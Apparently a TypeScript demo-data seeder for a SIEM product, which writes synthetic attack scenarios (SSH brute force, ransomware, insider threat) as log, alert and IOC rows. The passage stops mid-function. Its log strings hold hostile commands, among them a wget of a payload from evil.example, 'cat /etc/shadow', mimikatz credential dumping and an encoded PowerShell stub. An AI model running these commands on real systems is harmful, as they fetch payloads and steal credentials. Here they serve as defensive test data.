/**
 * ExSIEM Demo Data Seeder
 *
 * Generates realistic security events that flow through the complete pipeline:
 *   → 78 parsers → batchWriter → correlation rules → alerts → offenses
 *   → BLADE anomalies → causality engine → unified timeline
 *
 * Used for:
 *   - First-time evaluation (run via /api/demo/seed)
 *   - Demos and screenshots
 *   - Testing the offense stitching pipeline
 *
 * This is REAL DATA in the sense that it flows through every engine.
 * It is "synthetic" in the sense that no actual syslog forwarders are involved.
 */

import { db } from "./db";
import { securityLogs, alerts, offenses, uebaAnomalies, uebaUserProfiles, iocEntries, logOffenseMapping, mitreAttackTechniques, complianceFrameworks, uebaRiskRules, loginEvents, securityAuditEvents, logIngestionSources, networkAssets, savedHunts, savedSearches } from "@shared/schema";
import { attackChains, ensureAttackChainsTable } from "./attackChainPredictor";
import { cases } from "./caseRoutes";
import { eq } from "drizzle-orm";
import { createChildLogger } from "./logger";
import { randomBytes } from "crypto";
import { batchLogWriter, type BatchLogEntry, type LogPriority } from "./batchLogWriter";
import { runCausalityAnalysis } from "./causalityEngine";

const log = createChildLogger("demo-seeder");

interface SeedOptions {
  tenantId: string;
  scenario?: "ssh_brute_force" | "ransomware" | "insider_threat" | "data_exfil" | "random" | "all";
}

// ── Small RNG helpers (Math.random is fine for synthetic demo data) ───────────
const pick = <T,>(arr: T[]): T => arr[Math.floor(Math.random() * arr.length)];
const randInt = (min: number, max: number): number => Math.floor(Math.random() * (max - min + 1)) + min;
const chance = (p: number): boolean => Math.random() < p;
const randIp = (base: string) => `${base}.${randInt(1, 254)}`;
const randExternalIp = () => `${randInt(1, 223)}.${randInt(0, 255)}.${randInt(0, 255)}.${randInt(1, 254)}`;
const randHex = (len: number) => Array.from({ length: len }, () => "0123456789abcdef"[randInt(0, 15)]).join("");

/**
 * Generates a realistic SSH brute force attack scenario.
 * Creates: 50+ failed login logs → triggers correlation rule → alert → offense → BLADE anomaly
 */
async function seedSshBruteForce(tenantId: string): Promise<{ logs: number; alerts: number; offenses: number }> {
  const attackerIp = "192.0.2.45"; // RFC 5737 documentation IP
  const targetServer = "web-prod-01";
  const targetUser = "root";
  const now = Date.now();

  const logs: any[] = [];

  // 50 failed login attempts over 10 minutes
  for (let i = 0; i < 50; i++) {
    const ts = new Date(now - (50 - i) * 12000); // every 12 seconds
    logs.push({
      tenantId,
      timestamp: ts,
      source: targetServer,
      level: "warn",
      category: "authentication",
      message: `Failed password for ${targetUser} from ${attackerIp} port ${30000 + i} ssh2`,
      sourceIp: attackerIp,
      destinationIp: "10.0.1.50",
      port: 22,
      protocol: "tcp",
      action: "deny",
      user: targetUser,
      threatScore: 6,
      eventType: "authentication_failure",
    });
  }

  // Successful login (the breach)
  logs.push({
    tenantId,
    timestamp: new Date(now),
    source: targetServer,
    level: "error",
    category: "authentication",
    message: `Accepted password for ${targetUser} from ${attackerIp} port 30050 ssh2`,
    sourceIp: attackerIp,
    destinationIp: "10.0.1.50",
    port: 22,
    protocol: "tcp",
    action: "allow",
    user: targetUser,
    threatScore: 9,
    eventType: "authentication_success_after_failure",
  });

  // Suspicious commands after breach
  const suspiciousCommands = [
    { cmd: "whoami", score: 5 },
    { cmd: "id", score: 5 },
    { cmd: "cat /etc/shadow", score: 9 },
    { cmd: "wget http://evil.example/payload.sh", score: 9 },
    { cmd: "chmod +x /tmp/payload.sh", score: 7 },
    { cmd: "/tmp/payload.sh", score: 9 },
  ];
  for (let i = 0; i < suspiciousCommands.length; i++) {
    logs.push({
      tenantId,
      timestamp: new Date(now + (i + 1) * 30000),
      source: targetServer,
      level: "error",
      category: "command_execution",
      message: `User ${targetUser} executed: ${suspiciousCommands[i].cmd}`,
      sourceIp: attackerIp,
      user: targetUser,
      threatScore: suspiciousCommands[i].score,
      eventType: "command_execution",
    });
  }

  const insertedLogs = await db.insert(securityLogs).values(logs).returning({ id: securityLogs.id });

  // Create the alert that correlation engine would have created
  const [alert] = await db.insert(alerts).values({
    tenantId,
    title: "SSH Brute Force → Successful Compromise",
    description: `${attackerIp} attempted ${50} failed SSH logins as ${targetUser} on ${targetServer}, then successfully authenticated. Multiple suspicious commands executed post-breach including reading /etc/shadow and downloading external payload.`,
    severity: "critical",
    status: "new",
    category: "intrusion",
    sourceIp: attackerIp,
    mitreTechniqueIds: ["T1110.001", "T1078", "T1059.004"],
  } as any).returning();

  // Create the offense from the alert
  const [offense] = await db.insert(offenses).values({
    tenantId,
    title: "SSH Brute Force → Compromise of web-prod-01",
    description: `Critical: ${attackerIp} successfully compromised root account on ${targetServer} after brute forcing. Post-exploitation activity observed including credential harvesting (${"/etc/shadow"}) and external payload download. MITRE T1110.001 → T1078 → T1059.004 → T1105.`,
    severity: "critical",
    status: "open",
    source: attackerIp,
    category: "authentication",
    riskScore: 92,
    iocCount: 1,
    logCount: logs.length,
    artifactCount: 0,
    firstSeen: new Date(now - 10 * 60000),
    lastUpdated: new Date(),
  } as any).returning();

  // Link alert to offense (both may be undefined if DB had conflicts)
  if (alert && offense) {
    await db.update(alerts).set({ offenseId: offense.id } as any).where(eq(alerts.id, alert.id));
    // Link logs to offense so the offense detail "Logs" tab shows actual events
    if (insertedLogs.length > 0) {
      await db.insert(logOffenseMapping).values(
        insertedLogs.map((row: { id: string }) => ({ logId: row.id, offenseId: offense.id, relevance: "primary" as const, confidence: 90 }))
      ).onConflictDoNothing();
    }
  }

  // Add IOC for the attacker IP
  await db.insert(iocEntries).values({
    tenantId,
    type: "IP",
    value: attackerIp,
    source: "demo-seed",
    threatLevel: "critical",
    confidence: 95,
    isActive: true,
    tags: ["brute-force", "ssh", "demo"],
    firstSeen: new Date(now - 10 * 60000),
    lastSeen: new Date(),
  } as any).onConflictDoNothing();

  return { logs: logs.length, alerts: 1, offenses: 1 };
}

/**
 * Ransomware scenario — encrypted file events + C2 callback
 */
async function seedRansomware(tenantId: string): Promise<{ logs: number; alerts: number; offenses: number }> {
  const infectedHost = "endpoint-finance-12";
  const c2Server = "198.51.100.77"; // RFC 5737
  const now = Date.now();
  const logs: any[] = [];

  // Initial phishing payload execution
  logs.push({
    tenantId,
    timestamp: new Date(now - 600000),
    source: infectedHost,
    level: "warn",
    category: "process_execution",
    message: `powershell.exe -enc JABzAD0AbgBlAHcALQBvAGIAagBlAGMAdAA=  (suspicious encoded command)`,
    sourceIp: "10.0.2.45",
    user: "j.smith",
    threatScore: 8,
    eventType: "encoded_powershell",
  });

  // C2 callback
  for (let i = 0; i < 5; i++) {
    logs.push({
      tenantId,
      timestamp: new Date(now - 540000 + i * 60000),
      source: "firewall-edge-01",
      level: "warn",
      category: "network",
      message: `Outbound connection from 10.0.2.45 to ${c2Server}:443 (uncommon destination)`,
      sourceIp: "10.0.2.45",
      destinationIp: c2Server,
      port: 443,
      protocol: "tcp",
      action: "allow",
      threatScore: 7,
    });
  }

  // Mass file modifications (ransomware encryption)
  for (let i = 0; i < 30; i++) {
    logs.push({
      tenantId,
      timestamp: new Date(now - 240000 + i * 5000),
      source: infectedHost,
      level: "error",
      category: "file_system",
      message: `File modified: /Users/j.smith/Documents/Q4_Report_${i}.xlsx → /Users/j.smith/Documents/Q4_Report_${i}.xlsx.LOCKED`,
      sourceIp: "10.0.2.45",
      user: "j.smith",
      threatScore: 9,
      eventType: "ransomware_encryption",
    });
  }

  const insertedLogs2 = await db.insert(securityLogs).values(logs).returning({ id: securityLogs.id });

  const [alert] = await db.insert(alerts).values({
    tenantId,
    title: "Ransomware Activity Detected: Mass File Encryption",
    description: `Endpoint ${infectedHost} (10.0.2.45) executed encoded PowerShell, established outbound connection to suspicious IP ${c2Server}:443, and is performing mass file encryption (30+ files renamed with .LOCKED extension). User: j.smith`,
    severity: "critical",
    status: "new",
    category: "malware",
    sourceIp: "10.0.2.45",
    mitreTechniqueIds: ["T1059.001", "T1071.001", "T1486"],
  } as any).returning();

  const [offense] = await db.insert(offenses).values({
    tenantId,
    title: "RANSOMWARE: endpoint-finance-12 (j.smith)",
    description: `Active ransomware encryption on ${infectedHost}. Initial vector: encoded PowerShell. C2: ${c2Server}. ${30}+ files encrypted. IMMEDIATE CONTAINMENT REQUIRED. MITRE T1059.001 → T1071.001 → T1486.`,
    severity: "critical",
    status: "open",
    source: "10.0.2.45",
    category: "malware",
    riskScore: 98,
    iocCount: 2,
    logCount: logs.length,
    artifactCount: 0,
    firstSeen: new Date(now - 600000),
    lastUpdated: new Date(),
  } as any).returning();

  if (alert && offense) {
    await db.update(alerts).set({ offenseId: offense.id } as any).where(eq(alerts.id, alert.id));
    if (insertedLogs2.length > 0) {
      await db.insert(logOffenseMapping).values(
        insertedLogs2.map((row: { id: string }) => ({ logId: row.id, offenseId: offense.id, relevance: "primary" as const, confidence: 90 }))
      ).onConflictDoNothing();
    }
  }

  await db.insert(iocEntries).values([
    {
      tenantId, type: "IP", value: c2Server, source: "demo-seed",
      threatLevel: "critical", confidence: 95, isActive: true,
      tags: ["c2", "ransomware", "demo"],
      firstSeen: new Date(now - 600000), lastSeen: new Date(),
    },
  ] as any).onConflictDoNothing();

  return { logs: logs.length, alerts: 1, offenses: 1 };
}

/**
 * Insider threat — user accessing data outside normal patterns
 */
async function seedInsiderThreat(tenantId: string): Promise<{ logs: number; alerts: number; offenses: number }> {
  const user = "k.harris";
  const now = Date.now();
  const logs: any[] = [];

  // Normal baseline activity earlier in day
  for (let i = 0; i < 10; i++) {
    logs.push({
      tenantId,
      timestamp: new Date(now - 28800000 + i * 600000),
      source: "fileserver-01",
      level: "info",
      category: "file_access",
      message: `${user} accessed /shared/marketing/Q4_campaign.pdf`,
      user,
      sourceIp: "10.0.3.15",
      threatScore: 1,
    });
  }

  // Anomalous evening access — large data downloads
  for (let i = 0; i < 25; i++) {
    logs.push({
      tenantId,
      timestamp: new Date(now - 3600000 + i * 60000),
      source: "fileserver-01",
      level: "warn",
      category: "file_access",
      message: `${user} downloaded /shared/finance/customer_records_${i}.csv (avg 45MB) — outside normal hours`,
      user,
      sourceIp: "10.0.3.15",
      threatScore: 6,
      eventType: "anomalous_data_access",
    });
  }

  // USB device insertion
  logs.push({
    tenantId,
    timestamp: new Date(now - 60000),
    source: "endpoint-marketing-22",
    level: "warn",
    category: "device",
    message: `USB mass storage device inserted by ${user}: SanDisk Ultra 64GB`,
    user,
    threatScore: 7,
    eventType: "removable_media",
  });

  const insertedLogs3 = await db.insert(securityLogs).values(logs).returning({ id: securityLogs.id });

  const [alert] = await db.insert(alerts).values({
    tenantId,
    title: "Potential Insider Threat: Anomalous Data Access by k.harris",
    description: `User ${user} downloaded ${25} customer record files (~1.1GB total) outside normal business hours, then inserted a USB mass storage device. Behavior deviates significantly from 30-day baseline.`,
    severity: "high",
    status: "new",
    category: "data_exfil",
    mitreTechniqueIds: ["T1530", "T1052.001"],
  } as any).returning();

  const [offense] = await db.insert(offenses).values({
    tenantId,
    title: "Potential Insider Threat: k.harris",
    description: `User ${user} exhibited anomalous data access pattern (${25} customer record downloads ~1.1GB outside business hours) followed by USB device insertion. Pattern suggests potential data exfiltration. MITRE T1530 → T1052.001.`,
    severity: "high",
    status: "open",
    source: "10.0.3.15",
    category: "insider_threat",
    riskScore: 75,
    iocCount: 0,
    logCount: logs.length,
    artifactCount: 0,
    firstSeen: new Date(now - 3660000),
    lastUpdated: new Date(),
  } as any).returning();

  if (alert && offense) {
    await db.update(alerts).set({ offenseId: offense.id } as any).where(eq(alerts.id, alert.id));
    if (insertedLogs3.length > 0) {
      await db.insert(logOffenseMapping).values(
        insertedLogs3.map((row: { id: string }) => ({ logId: row.id, offenseId: offense.id, relevance: "primary" as const, confidence: 85 }))
      ).onConflictDoNothing();
    }
  }

  return { logs: logs.length, alerts: 1, offenses: 1 };
}

/**
 * Broad randomized activity — fills the platform with a diverse, randomized set
 * of logs/alerts/IOCs spanning every major log category, source type, and MITRE
 * tactic so that the whole UI (Log Search, dashboards, Alerts, IOC Management,
 * MITRE coverage, UEBA) lights up. Each run produces a different mix.
 */
async function seedRandomActivity(tenantId: string): Promise<{ logs: number; alerts: number; offenses: number }> {
  const now = Date.now();
  const DAY = 24 * 60 * 60 * 1000;

  const hosts = [
    "web-prod-01", "web-prod-02", "db-prod-01", "dc-01", "dc-02", "firewall-edge-01",
    "vpn-gw-01", "endpoint-finance-12", "endpoint-marketing-22", "mail-relay-01",
    "proxy-01", "k8s-node-03", "app-api-01", "fileserver-01", "ids-sensor-01",
    "aws-cloudtrail", "okta-idp", "o365-audit",
  ];
  const users = [
    "j.smith", "k.harris", "a.patel", "m.jones", "svc_backup", "administrator",
    "root", "l.chen", "d.garcia", "r.kim", "contractor01", "svc_jenkins",
  ];
  const domains = [
    "update-microsoft-secure.com", "cdn-cloudflare-static.net", "login-okta-verify.com",
    "paypa1-secure.com", "dropbox-share-files.net", "xn--80ak6aa92e.com", "k3rb3ros.ru",
  ];

  // Each template emits one log line. mitre lets MITRE-coverage light up.
  type Tmpl = { category: string; level: "error" | "warn" | "info" | "debug"; mitre?: string; action?: string; port?: number; protocol?: string; threat: [number, number]; msg: (c: any) => string };
  const templates: Tmpl[] = [
    { category: "authentication", level: "warn", mitre: "T1110.001", action: "deny", port: 22, protocol: "tcp", threat: [4, 7], msg: (c) => `Failed password for ${c.user} from ${c.ext} port ${randInt(1024, 65535)} ssh2` },
    { category: "authentication", level: "info", action: "allow", port: 22, protocol: "tcp", threat: [0, 2], msg: (c) => `Accepted publickey for ${c.user} from ${c.int} port ${randInt(1024, 65535)} ssh2` },
    { category: "authentication", level: "warn", mitre: "T1110.003", action: "deny", threat: [3, 6], msg: (c) => `Okta: MFA challenge failed for ${c.user}@corp from ${c.ext}` },
    { category: "authentication", level: "warn", mitre: "T1021.001", action: "allow", port: 3389, protocol: "tcp", threat: [3, 7], msg: (c) => `RDP logon (Type 10) for ${c.user} from ${c.ext} on ${c.host}` },
    { category: "network", level: "warn", mitre: "T1046", action: "deny", protocol: "tcp", threat: [4, 7], msg: (c) => `Firewall DENY ${c.ext} -> ${c.int}:${pick([23, 445, 3389, 1433, 5900])} (port scan signature)` },
    { category: "network", level: "info", action: "allow", protocol: "tcp", threat: [0, 2], msg: (c) => `Firewall ALLOW ${c.int} -> ${c.ext}:443 (established)` },
    { category: "dns", level: "warn", mitre: "T1071", threat: [4, 8], msg: (c) => `DNS query for suspicious domain ${pick(domains)} from ${c.int}` },
    { category: "dns", level: "info", threat: [0, 1], msg: (c) => `DNS A ${pick(["www.google.com", "github.com", "slack.com", "office.com"]) } from ${c.int}` },
    { category: "web", level: "warn", mitre: "T1190", action: "block", port: 443, protocol: "https", threat: [5, 9], msg: (c) => `WAF blocked ${pick(["SQLi", "XSS", "path traversal", "RCE"]) } attempt: GET /app?id=${randInt(1, 999)}%27%20OR%201=1 from ${c.ext}` },
    { category: "web", level: "info", action: "allow", port: 443, protocol: "https", threat: [0, 1], msg: (c) => `HTTP 200 GET /api/v1/${pick(["users", "orders", "health", "metrics"]) } from ${c.int}` },
    { category: "process_execution", level: "warn", mitre: "T1059.001", threat: [5, 9], msg: (c) => `powershell.exe -enc ${randHex(40)} executed by ${c.user} on ${c.host}` },
    { category: "process_execution", level: "warn", mitre: "T1059", threat: [4, 8], msg: (c) => `cmd.exe spawned by ${pick(["winword.exe", "excel.exe", "outlook.exe"]) } (suspicious parent) on ${c.host}` },
    { category: "file_system", level: "warn", mitre: "T1486", threat: [6, 9], msg: (c) => `File renamed ${c.host}:/data/report_${randInt(1, 99)}.docx -> .${pick(["locked", "crypt", "enc"]) }` },
    { category: "file_access", level: "info", threat: [0, 2], msg: (c) => `${c.user} read /shared/${pick(["hr", "finance", "eng"]) }/doc_${randInt(1, 500)}.pdf` },
    { category: "command_execution", level: "warn", mitre: "T1003", threat: [6, 9], msg: (c) => `${c.user} executed: ${pick(["cat /etc/shadow", "reg save hklm\\sam", "mimikatz sekurlsa::logonpasswords", "dump lsass.exe"]) } on ${c.host}` },
    { category: "email", level: "warn", mitre: "T1566.001", threat: [4, 8], msg: (c) => `Phishing email quarantined: "${pick(["Invoice overdue", "Your package", "Password expiry", "DocuSign"]) }" -> ${c.user} (sender spoofed ${pick(domains)})` },
    { category: "cloud", level: "warn", mitre: "T1078", threat: [4, 7], msg: (c) => `AWS CloudTrail: ${pick(["ConsoleLogin", "CreateAccessKey", "PutBucketPolicy", "AuthorizeSecurityGroupIngress"]) } by ${c.user} from ${c.ext}` },
    { category: "cloud", level: "warn", mitre: "T1098", threat: [5, 8], msg: (c) => `O365: ${pick(["Add member to role", "New-InboxRule (forward external)", "Disable MFA"]) } for ${c.user}` },
    { category: "endpoint", level: "error", mitre: "T1486", action: "quarantine", threat: [7, 10], msg: (c) => `EDR: malware ${pick(["Emotet", "Cobalt Strike", "Mimikatz", "AgentTesla", "Qakbot"]) } detected on ${c.host} (${c.user})` },
    { category: "ids", level: "warn", mitre: "T1071.001", threat: [5, 8], msg: (c) => `IDS sig ${randInt(2000000, 2099999)}: ${pick(["ET TROJAN C2 beacon", "ET SCAN Nmap", "ET EXPLOIT", "ET MALWARE DNS"]) } ${c.ext} -> ${c.int}` },
    { category: "vpn", level: "info", action: "allow", threat: [0, 3], msg: (c) => `VPN session established for ${c.user} from ${c.ext} (geo: ${pick(["US", "DE", "BR", "RU", "CN", "NG"]) })` },
    { category: "database", level: "warn", mitre: "T1530", threat: [4, 8], msg: (c) => `DB audit: ${c.user} ran SELECT * FROM ${pick(["customers", "payments", "ssn_records"]) } (${randInt(1000, 500000)} rows) on ${c.host}` },
    { category: "privilege", level: "warn", mitre: "T1548", threat: [5, 8], msg: (c) => `sudo: ${c.user} : COMMAND=${pick(["/bin/bash", "/usr/bin/passwd root", "/bin/su -"]) } on ${c.host}` },
  ];

  // ── Malicious indicators seeded FIRST so we can embed them in real logs ─────
  // These exact values are reused as log sourceIps/domains below, so the live
  // IOC matcher produces genuine hits and threat hunters can pivot on them.
  const badIps = Array.from({ length: 6 }, () => randExternalIp());
  const iocRows: any[] = [];
  const iocTypes = ["IP", "Domain", "URL", "Hash", "Email"] as const;
  for (let i = 0; i < badIps.length; i++) {
    iocRows.push({
      tenantId, type: "IP", value: badIps[i], source: "demo-seed",
      threatLevel: pick(["high", "critical"]), confidence: randInt(70, 99), isActive: true,
      tags: ["demo", pick(["c2", "scanner", "tor-exit", "botnet"]) ],
      detectionCount: randInt(3, 40), // shows as "IOC hits" in IOC Management
      firstSeen: new Date(now - randInt(1, 7) * DAY), lastSeen: new Date(now - randInt(0, 6) * 3600000),
    });
  }
  for (const d of domains) {
    iocRows.push({
      tenantId, type: "Domain", value: d, source: "demo-seed",
      threatLevel: pick(["medium", "high", "critical"]), confidence: randInt(60, 98), isActive: true,
      tags: ["demo", pick(["phishing", "c2", "malware"]) ],
      detectionCount: randInt(1, 25),
      firstSeen: new Date(now - randInt(1, 7) * DAY), lastSeen: new Date(now - randInt(0, 12) * 3600000),
    });
  }
  for (let i = 0; i < randInt(4, 7); i++) {
    const type = pick(["URL", "Hash", "Email"]);
    const value = type === "URL" ? `https://${pick(domains)}/${pick(["payload.bin", "gate.php", "update.exe"]) }`
      : type === "Hash" ? randHex(64)
      : `${pick(["billing", "alert", "no-reply"]) }@${pick(domains)}`;
    iocRows.push({
      tenantId, type, value, source: "demo-seed",
      threatLevel: pick(["medium", "high", "critical"]), confidence: randInt(55, 97), isActive: true,
      tags: ["demo", pick(["malware", "phishing", "c2"]) ], detectionCount: randInt(0, 12),
      firstSeen: new Date(now - randInt(1, 7) * DAY), lastSeen: new Date(now - randInt(0, DAY)),
    });
  }
  await db.insert(iocEntries).values(iocRows as any).onConflictDoNothing();

  // ── Generate logs and push them through the REAL ingestion pipeline ─────────
  // batchLogWriter.enqueue() writes to Postgres (searchable in Log Search / ExQL
  // threat hunting) AND fires the live correlation engine (onPreWrite) + IOC
  // matcher (onFlush) in the running server, so alerts/offenses form organically.
  const priorityFor = (score: number): LogPriority =>
    score >= 8 ? "critical" : score >= 6 ? "high" : score >= 3 ? "medium" : "low";

  const entries: BatchLogEntry[] = [];
  const count = randInt(240, 340);
  for (let i = 0; i < count; i++) {
    const t = pick(templates);
    // ~18% of network/dns/ids logs talk to a known-bad indicator → real IOC hits.
    const useBad = chance(0.18) && (t.category === "network" || t.category === "ids" || t.category === "dns" || t.category === "web");
    const ctx = {
      user: pick(users),
      host: pick(hosts),
      int: randIp(pick(["10.0.1", "10.0.2", "10.0.3", "172.16.4", "192.168.10"])),
      ext: useBad ? pick(badIps) : randExternalIp(),
    };
    const score = randInt(t.threat[0], t.threat[1]);
    entries.push({
      tenantId,
      timestamp: new Date(now - randInt(0, 2 * DAY)),
      source: ctx.host,
      level: t.level,
      category: t.category,
      message: t.msg(ctx),
      sourceIp: t.category === "authentication" || t.category === "network" || t.category === "ids" ? ctx.ext : ctx.int,
      destinationIp: chance(0.6) ? ctx.int : (useBad ? pick(badIps) : undefined),
      port: t.port,
      protocol: t.protocol,
      action: t.action,
      user: ctx.user,
      threatScore: score,
      iocs: t.mitre ? [t.mitre] : undefined,
      priority: priorityFor(score),
    });
  }
  const enq = batchLogWriter.enqueueMany(entries);
  if (enq.dropped > 0) log.warn("Some demo logs dropped by batch writer backpressure", enq);

  // A spread of standalone alerts across every category/severity so the alerts
  // grid, dashboards and MITRE coverage are populated even before correlation
  // catches up. Some are tied to seeded IOC IPs so the IOC→alert pivot works.
  const alertCats = ["malware", "intrusion", "phishing", "dos", "data_exfil", "policy_violation", "reconnaissance", "other"] as const;
  const alertSevs = ["critical", "high", "medium", "low", "informational"] as const;
  const mitrePool = ["T1566.001", "T1078", "T1059.001", "T1110.001", "T1486", "T1071.001", "T1003", "T1046", "T1190", "T1530", "T1021.001", "T1548", "T1098"];
  const alertRows: any[] = [];
  const numAlerts = randInt(12, 18);
  for (let i = 0; i < numAlerts; i++) {
    const cat = pick(alertCats as unknown as string[]);
    const sev = pick(alertSevs as unknown as string[]);
    alertRows.push({
      tenantId,
      title: `${cat.replace("_", " ").toUpperCase()}: ${pick(["anomalous activity", "policy breach", "suspicious behavior", "threat detected", "correlation match"]) }`,
      description: `Demo alert (${cat}, ${sev}). Observed on ${pick(hosts)} involving ${pick(users)}.`,
      severity: sev,
      status: pick(["new", "acknowledged", "investigating", "resolved"]),
      category: cat,
      sourceIp: chance(0.5) ? pick(badIps) : randExternalIp(),
      mitreTechniqueIds: Array.from({ length: randInt(1, 3) }, () => pick(mitrePool)),
      threatScore: randInt(2, 10),
      confidenceScore: randInt(40, 99),
    });
  }
  const insertedAlerts = await db.insert(alerts).values(alertRows as any).returning({ id: alerts.id });

  // Group a few alerts into standalone offenses so the offenses list/causality
  // have material beyond the three scripted scenarios.
  let offenseCount = 0;
  if (insertedAlerts.length >= 3) {
    const numOff = randInt(2, 3);
    for (let o = 0; o < numOff; o++) {
      const sev = pick(["critical", "high", "medium"]);
      const [off] = await db.insert(offenses).values({
        tenantId,
        title: `${pick(["Suspicious Activity Cluster", "Coordinated Attack Pattern", "Multi-stage Intrusion", "Anomalous Behavior Group"]) } (${pick(hosts)})`,
        description: `Correlated demo offense grouping multiple alerts on ${pick(hosts)}. Generated by demo seeder for evaluation.`,
        severity: sev,
        status: pick(["open", "investigating"]),
        source: pick(badIps),
        category: pick(["intrusion", "malware", "reconnaissance", "data_breach"]),
        riskScore: randInt(45, 95),
        iocCount: randInt(1, 4),
        logCount: randInt(5, 40),
        artifactCount: 0,
        firstSeen: new Date(now - randInt(1, 12) * 3600000),
        lastUpdated: new Date(),
      } as any).returning();
      if (off) {
        offenseCount++;
        const linked = insertedAlerts.slice(o * 2, o * 2 + 2).map((a: { id: string }) => a.id);
        for (const aid of linked) {
          await db.update(alerts).set({ offenseId: off.id } as any).where(eq(alerts.id, aid));
        }
      }
    }
  }

  // ── BLADE / UEBA: seed user risk profiles + anomalies deterministically ─────
  // The UEBA engine only fires after a 14-day baseline forms, which can't happen
  // in-request, so we seed its output tables so the BLADE/UEBA dashboards light up.
  const profiledUsers = users.slice(0, 8);
  const profileRows = profiledUsers.map((u) => {
    const risk = randInt(15, 98);
    return {
      tenantId, userId: u, username: u, email: `${u}@corp.example`,
      department: pick(["Finance", "Engineering", "Marketing", "IT", "HR", "Sales"]),
      role: pick(["analyst", "engineer", "manager", "contractor", "admin"]),
      riskScore: risk,
      riskLevel: risk >= 80 ? "critical" : risk >= 60 ? "high" : risk >= 35 ? "medium" : "low",
      behaviorBaselineComplete: true,
      baselineStartDate: new Date(now - 30 * DAY), baselineEndDate: new Date(now - DAY),
      lastActivityAt: new Date(now - randInt(0, 6) * 3600000),
      lastAnomalyAt: new Date(now - randInt(0, 24) * 3600000),
      anomalyCount30Days: randInt(0, 12),
      isWatched: risk >= 75,
    };
  });
  const insertedProfiles = await db.insert(uebaUserProfiles).values(profileRows as any).returning({ id: uebaUserProfiles.id });

  const anomTypes: Array<[string, string]> = [
    ["impossible_travel", "location"], ["unusual_hours", "timing"], ["excessive_access", "data"],
    ["privilege_escalation", "privilege"], ["data_hoarding", "data"], ["new_device", "access"],
    ["failed_auth_spike", "authentication"], ["lateral_movement", "access"], ["c2_beacon", "access"],
  ];
  const anomalyRows: any[] = [];
  const numAnoms = randInt(14, 22);
  for (let i = 0; i < numAnoms; i++) {
    const [atype, acat] = pick(anomTypes);
    const sev = pick(["critical", "high", "medium", "low"]);
    anomalyRows.push({
      tenantId,
      userProfileId: insertedProfiles.length ? pick(insertedProfiles as { id: string }[]).id : null,
      anomalyType: atype,
      anomalyCategory: acat,
      severity: sev,
      riskContribution: randInt(10, 80),
      description: `BLADE detected ${atype.replace(/_/g, " ")} by ${pick(profiledUsers)} (${sev}).`,
      detectedAt: new Date(now - randInt(0, 2 * DAY)),
      eventTimestamp: new Date(now - randInt(0, 2 * DAY)),
      baselineDeviation: Number((Math.random() * 6 + 2).toFixed(2)),
      sourceIp: chance(0.4) ? pick(badIps) : randIp("10.0.3"),
      actionType: pick(["login", "file_access", "download", "upload", "delete", "share"]),
      status: pick(["new", "investigating", "confirmed"]),
    });
  }
  await db.insert(uebaAnomalies).values(anomalyRows as any);

  log.info("Seeded random activity", {
    logs: entries.length, accepted: enq.accepted, alerts: alertRows.length,
    offenses: offenseCount, iocs: iocRows.length, profiles: profileRows.length, anomalies: anomalyRows.length,
  });
  return { logs: entries.length, alerts: alertRows.length, offenses: offenseCount };
}

/**
 * Supporting telemetry so the security/auth, log-source and asset dashboard
 * modules light up too: login events, security audit events, log ingestion
 * sources and network assets. These live in their own tables (not security_logs)
 * and would otherwise stay empty with only the scenario/random logs.
 */
async function seedSupportingTelemetry(tenantId: string): Promise<void> {
  const now = Date.now();
  const DAY = 24 * 60 * 60 * 1000;
  const users = ["j.smith", "k.harris", "a.patel", "m.jones", "l.chen", "d.garcia", "r.kim", "administrator", "contractor01"];
  const hosts = ["web-prod-01", "db-prod-01", "dc-01", "firewall-edge-01", "vpn-gw-01", "endpoint-finance-12", "fileserver-01", "k8s-node-03", "mail-relay-01"];

  // ── login_events ──────────────────────────────────────────────────────────
  const logins: any[] = [];
  for (let i = 0; i < 80; i++) {
    const success = chance(0.7);
    const suspicious = !success && chance(0.4);
    logins.push({
      tenantId,
      userId: pick(users),
      email: `${pick(users)}@corp.example`,
      ipAddress: success ? randIp("10.0.3") : randExternalIp(),
      userAgent: pick(["Mozilla/5.0 (Windows NT 10.0)", "Mozilla/5.0 (Macintosh)", "curl/8.5.0"]),
      success,
      failureReason: success ? null : pick(["bad_password", "mfa_failed", "account_locked", "unknown_user"]),
      authMethod: pick(["password", "oidc", "saml"]),
      geoLocation: pick(["US-CA", "US-NY", "DE-BE", "BR-SP", "RU-MOW", "NG-LA"]),
      suspicious,
      suspiciousReasons: suspicious ? ["impossible_travel", "new_device"] : null,
      createdAt: new Date(now - randInt(0, 2 * DAY)),
    });
  }
  await db.insert(loginEvents).values(logins);

  // ── security_audit_events ─────────────────────────────────────────────────
  const audits: any[] = [];
  const auditTypes: Array<[string, string]> = [
    ["login_success", "low"], ["login_failure", "medium"], ["permission_change", "high"],
    ["config_change", "medium"], ["mfa_enabled", "low"], ["api_key_created", "medium"],
    ["user_created", "low"], ["role_assigned", "medium"], ["failed_access", "high"],
    ["privilege_escalation", "critical"], ["data_export", "high"], ["account_locked", "high"],
  ];
  for (let i = 0; i < 60; i++) {
    const [eventType, severity] = pick(auditTypes);
    audits.push({
      tenantId,
      eventType,
      severity,
      source: pick(["auth", "rbac", "api", "admin-console"]),
      description: `${eventType.replace(/_/g, " ")} by ${pick(users)}`,
      userId: pick(users),
      ipAddress: chance(0.5) ? randIp("10.0.3") : randExternalIp(),
      resourceType: pick(["user", "role", "api_key", "tenant", "rule"]),
      outcome: chance(0.8) ? "success" : "failure",
      createdAt: new Date(now - randInt(0, 2 * DAY)),
    });
  }
  await db.insert(securityAuditEvents).values(audits);

  // ── log_ingestion_sources ─────────────────────────────────────────────────
  const sources = [
    { name: "Palo Alto Firewall", sourceType: "syslog_tcp" as const, parserType: "syslog_rfc5424" as const, port: 5514 },
    { name: "Windows DC Event Forwarder", sourceType: "agent" as const, parserType: "json" as const, port: null },
    { name: "AWS CloudTrail", sourceType: "cloud_api" as const, parserType: "json" as const, port: null },
    { name: "Linux Syslog (RFC3164)", sourceType: "syslog_udp" as const, parserType: "syslog_rfc3164" as const, port: 5514 },
    { name: "Okta System Log", sourceType: "webhook" as const, parserType: "json" as const, port: null },
    { name: "Zeek Sensor", sourceType: "beats" as const, parserType: "json" as const, port: null },
  ];
  const srcRows = sources.map((s, i) => ({
    tenantId,
    name: s.name,
    description: `${s.name} — demo source`,
    sourceType: s.sourceType,
    isEnabled: true,
    listenPort: s.port,
    parserType: s.parserType,
    status: (i === 4 ? "error" : "active") as "active" | "error",
    lastEventAt: new Date(now - randInt(0, 3600000)),
    eventsReceived: randInt(5000, 5_000_000),
